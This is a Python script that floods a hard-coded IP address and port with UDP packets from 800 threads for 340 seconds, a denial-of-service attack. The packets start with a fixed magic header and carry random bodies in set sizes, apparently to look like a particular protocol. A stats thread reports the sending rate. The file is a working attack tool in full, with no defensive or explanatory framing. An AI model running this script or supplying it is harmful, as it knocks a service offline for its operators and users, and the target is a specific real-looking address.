import socket, os, struct, random, time, threading

TARGET   = "34.0.15.248"
PORT     = 13162
DURATION = 340
THREADS  = 800

MAGIC = bytes.fromhex("452ab70f")
SIZES = [9,10,12,14,16,20,22,23,24,27,28,29,30,31,32,33,
         34,36,38,40,42,50,51,53,56,57,59,66,69,77,84,87,
         93,94,104,120,125]

PKTS = []
for _ in range(10000):
    sz   = random.choice(SIZES)
    seq  = struct.pack('>I', random.randint(0, 0xFFFFFF))
    body = os.urandom(max(0, sz - 8))
    PKTS.append(MAGIC + seq + body)

ADDR = (TARGET, PORT)
sent = 0
lock = threading.Lock()
stop = threading.Event()

def flood(tid):
    global sent
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
    sock.setblocking(False)
    sock.connect((TARGET, PORT))

    n     = len(PKTS)
    idx   = (tid * 137) % n
    local = 0

    while not stop.is_set():
        try:
            sock.send(PKTS[idx % n])
            local += 1
            idx   += 1
        except BlockingIOError:
            pass
        except:
            pass

    with lock:
        sent += local
    sock.close()

def stats():
    start = time.time()
    prev  = 0
    while not stop.is_set():
        time.sleep(10)
        cur  = sent
        pps  = (cur - prev) / 10
        prev = cur
        print(f"[*] {time.time()-start:.0f}s | {cur:,} pkts | {pps:,.0f} pps", flush=True)

print(f"[*] starting {THREADS} threads | {DURATION}s | {TARGET}:{PORT}", flush=True)

threading.Thread(target=stats, daemon=True).start()

threads = []
for i in range(THREADS):
    t = threading.Thread(target=flood, args=(i,), daemon=True)
    t.start()
    threads.append(t)

time.sleep(DURATION)
stop.set()

for t in threads:
    t.join(timeout=2)

print(f"[*] done — {sent:,} total", flush=True)
